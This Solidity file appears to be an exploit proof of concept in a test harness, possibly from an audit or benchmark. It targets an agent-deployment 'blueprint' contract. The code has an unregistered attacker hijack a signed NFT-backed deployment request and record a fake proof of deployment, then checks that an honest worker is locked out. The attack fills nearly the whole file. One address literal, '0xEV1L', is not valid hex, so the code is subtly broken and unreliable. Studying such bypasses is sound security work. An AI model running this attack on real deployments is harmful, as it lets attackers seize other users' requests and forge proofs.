// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9001_L11_r2 is ExhibitHarness {
    MockERC721 nft;
    string proposal = "base64Proposal";
    string serverURL = "app.crestal.network";

    function _makeNftRequest(uint256 pk, uint256 tokenId, bytes32 pid) private returns (bytes32 requestID) {
        address signer = vm.addr(pk);
        nft.mint(signer, tokenId);
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        vm.prank(address(0xBEEF)); // relayer
        requestID = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), serverURL, abi.encodePacked(r, s, v), tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pidA = bytes32(uint256(0x1111));
        bytes32 pidB = bytes32(uint256(0x2222));
        bytes32 reqA = _makeNftRequest(0xA11CE, 1, pidA);
        bytes32 reqB = _makeNftRequest(0xB22B, 2, pidB);

        address honestWorker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        address worker2 = address(0x7777);

        // probe before: a legitimate worker picks up an open request (must succeed)
        vm.prank(honestWorker);
        (bool okBefore,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidA, reqA)
        );
        _probe("workerPickup", address(blueprint), abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidA, reqA));
        assertTrue(okBefore, "probe setup failed");

        // attacker (unregistered contract) hijacks request B
        address attacker = address(0xEV1L);
        _attacker(attacker);
        _victim(vm.addr(0xB22B));
        _protocol(address(blueprint));

        bool ok = _bypass("unregisteredWorkerAcceptsDeployment", address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB));
        assertTrue(ok, "bypass failed");

        // attacker submits a fraudulent proof of deployment
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pidB, reqB, "FAKE_PROOF");
        assertEq(blueprint.getDeploymentProof(reqB), "FAKE_PROOF", "no fake proof recorded");

        // probe after: a fresh honest worker cannot pick up the hijacked request
        vm.prank(worker2);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB)
        );
        _probe("workerPickup", address(blueprint), abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB));
        assertFalse(okAfter, "hijack failed: worker2 still picked up request");
    }
}
